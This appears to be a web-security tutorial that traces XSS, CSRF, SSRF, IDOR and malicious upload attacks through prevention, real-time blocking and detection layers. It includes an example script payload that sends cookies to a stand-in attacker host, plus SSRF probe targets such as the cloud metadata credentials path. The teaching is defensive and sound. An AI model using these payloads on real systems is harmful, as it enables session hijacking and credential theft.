---
title: "End-to-end defence in action: tracing five real attacks across a modern web stack"
date: 2026-12-31
summary: Walking five concrete attack chains — XSS, CSRF, SSRF, IDOR/tampering, and malicious uploads/webhooks — through prevent, block in real time, and detect and respond.
series: web-security
order: 506
part: Verify, detect and respond
draft: false
---

**What you'll learn:** how every control in this series fits together against five realistic attack chains, what breaks if you remove a single layer, and how automated CI tests verify the whole stack end to end.

Individual security features look neat in isolation, yet real attackers chain gaps across layers. Here is our complete reference stack:

```text
Browser ──▶ Cloudflare Edge (WAF, TLS, Rate limit, x-origin-secret)
         ──▶ Outbound Tunnel (0 inbound HTTP ports)
         ──▶ Web app / BFF (Next.js SSG+Hash CSP / SSR+Nonce CSP, HttpOnly cookie)
         ──▶ API (Fastify: AuthN/AuthZ, Zod, publicFetch, signatures, Idempotency-Key)
         ──▶ Worker (sharp, SVG sanitizer, write-once builds)
         ──▶ PostgreSQL 17 (least-privilege role, immutability triggers) + Object Storage (SHA-256)
         ──▶ Observability (Grafana / Loki alerts, CSP reports, CloudTrail, backups)
```

Below we trace **five real attacks** through all three stages: **Prevent**, **Block in real time**, and **Detect and respond**.

---

## Attack 1: XSS injection (Stored or Reflected)

- **How the attacker strikes:** saves a brand name or passes a field like `Acme"><script>fetch("https://evil.example/steal?c="+document.cookie);fetch("/api/brands/123",{method:"DELETE"})</script>`.
- **Without defence:** the browser executes the script, hijacks the session if tokens live in `localStorage`, or deletes records directly as the victim.
- **Stage 1 · Prevent:** React escapes plain text nodes automatically; JSON-LD escapes `<` as `\u003c`; CI runs a browser e2e test asserting every route contains only authorized scripts plus OWASP ZAP passive scanning.
- **Stage 2 · Block in real time:**
  - Dynamic SSR routes enforce `script-src 'nonce-<random>' 'strict-dynamic'` — the attacker cannot guess the per-request nonce.
  - Static SSG routes enforce `script-src 'sha256-...' 'strict-dynamic'` — the injected script's hash does not match.
  - Even if CSP were bypassed, the API token lives in an `HttpOnly` cookie, so `document.cookie` cannot read it.
- **Stage 3 · Detect & respond:** CSP violation reports surface blocked attempts that the backend would otherwise never see; postmortem fixes the escaping bug and adds a regression test.

---

## Attack 2: Cross-site request forgery (CSRF)

- **How the attacker strikes:** tricks a logged-in victim into visiting `https://evil.example`, which auto-submits a hidden `<form method="POST">` targeting `/api/brands/123`.
- **Without defence:** the browser sends the victim's session cookie automatically and the server deletes the brand.
- **Stage 1 · Prevent:** cookie security flags (`HttpOnly; Secure; SameSite=Lax`) are enforced by config and verified by CI e2e tests sending spoofed `Origin: https://evil.example` and `Sec-Fetch-Site: cross-site` headers.
- **Stage 2 · Block in real time:** the browser withholds the `SameSite=Lax` cookie on cross-site `POST`/`DELETE`, *and* the BFF proxy rejects mismatched `Sec-Fetch-Site` / `Origin` with `403` before anything reaches the API. Irreversible deletes also require an exact JSON confirmation string.
- **Stage 3 · Detect & respond:** spikes in `403 cross_site` responses appear in Grafana/Loki alerts, pointing to either a bug or active CSRF probing.

---

## Attack 3: SSRF probing internal networks and cloud metadata

- **How the attacker strikes:** submits `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, `http://127.0.0.1:6379`, a `302` redirect to an internal IP, or a DNS rebinding domain to a URL-checking endpoint.
- **Without defence:** the backend acts as a proxy into the private network, stealing temporary IAM credentials or probing Redis/PostgreSQL.
- **Stage 1 · Prevent:** `publicFetch` enforces `http:`/`https:` only, resolves and validates IPs at connection time against private/loopback/link-local CIDRs, handles redirects manually, and enforces timeouts and byte caps. CI tests every blocked CIDR and redirect hop.
- **Stage 2 · Block in real time:** `publicFetch` rejects the request immediately; even if bypassed, **IMDSv2** blocks simple GET metadata reads, databases require passwords, and outbound-only tunnels expose zero inbound HTTP ports.
- **Stage 3 · Detect & respond:** rejected SSRF attempts emit structured warning logs; AWS CloudTrail monitors for unexpected IAM credential usage.

---

## Attack 4: Cross-tenant IDOR and mutating immutable history

- **How the attacker strikes:** logs in as Account B with a valid token, swaps the URL ID to Account A's `brand_id`/`version_id`/`token_id`, or sends `PATCH`/`DELETE` to an immutable saved version.
- **Without defence:** Account B reads or deletes Account A's private data (OWASP API #1) or silently alters historical assets.
- **Stage 1 · Prevent:** every query scopes `WHERE id = $1 AND account_id = $2`; PostgreSQL runs with a least-privilege app role and immutability triggers (allowing deletion only through tightly scoped `SECURITY DEFINER` functions). CI tests *every* resource type cross-account (`404`) and executes raw SQL `UPDATE` tests expecting trigger failure.
- **Stage 2 · Block in real time:** foreign IDs return `404` (preventing ID enumeration); mutating endpoints return `405`; DB triggers abort any illegal `UPDATE`/`DELETE`; SHA-256 verification on read refuses tampered files (`500`).
- **Stage 3 · Detect & respond:** Grafana alerts on spikes in `404` probing and any `asset_corrupt` / `pack_corrupt` integrity mismatch; verified backups allow full restore if storage or DB suffered corruption.

---

## Attack 5: Malicious file uploads and forged webhooks

- **How the attacker strikes:**
  - Uploads a disguised executable renamed `.png`, an SVG carrying `<script>` / external `<image href=...>`, or a 50,000 × 50,000 px decompression bomb to OOM the worker.
  - Sends forged bounce or payment events straight to the public webhook endpoint to block victim emails or spoof paid upgrades.
- **Without defence:** worker OOMs take down the service, raw SVGs trigger Stored XSS, or fake webhooks corrupt account/billing state.
- **Stage 1 · Prevent:** proxy caps upload bytes (10 MB), API checks magic bytes and sanitizes SVGs, image decoder caps pixel count, uploads store by SHA-256 hash write-once. Webhooks are routed to a dedicated API path with `Idempotency-Key` / `event_id` deduplication. CI tests disguised files, malicious SVGs, bad webhook signatures, and missing origin secrets.
- **Stage 2 · Block in real time:** bad files are rejected before hitting storage; forged webhooks fail the edge-injected `x-origin-secret` check, cryptographic signature verification (RSA or HMAC on raw bytes), and timestamp window. Duplicate deliveries hit the `UNIQUE` event constraint and become no-ops.
- **Stage 3 · Detect & respond:** alerts watch `origin_refused`, invalid webhook signatures, worker memory/restarts, and outbound email bounce spikes; scheduled reconciliation jobs catch any missed legitimate events.

---

## Summary matrix: how the three stages cover every attack

| Attack | Stage 1 · Prevent (Design + CI) | Stage 2 · Block in real time | Stage 3 · Detect & respond |
| --- | --- | --- | --- |
| **1. XSS** | Escaping, JSON-LD `\u003c`, browser nonce e2e, ZAP | Strict CSP (Nonce / Hash) + `HttpOnly` cookie | CSP violation reports + patch & regression test |
| **2. CSRF** | `SameSite=Lax`, foreign-origin e2e test | Browser `SameSite` + proxy `403` + confirm name | `403 cross_site` metric/log spike |
| **3. SSRF** | `publicFetch` IP validation + CIDR/redirect tests | Socket IP block + IMDSv2 + private network | SSRF reject logs + CloudTrail IAM watch |
| **4. IDOR / Tampering** | Scoped SQL, triggers, cross-account e2e (`404`) | `404`/`405` + DB triggers + SHA-256 read verify | `404` spike & `*_corrupt` alerts + tested backups |
| **5. Uploads / Webhooks** | Magic bytes, SVG sanitizer, raw-body signing tests | Size/pixel caps + origin secret + signature + dedupe | Bounce/signature/OOM alerts + reconciliation |

> [!PRINCIPLE] Core principle
> Strong security comes from boring, verifiable layers working together: prevent bugs in design and CI, block attacks automatically at every boundary, and monitor every layer so nothing fails silently.
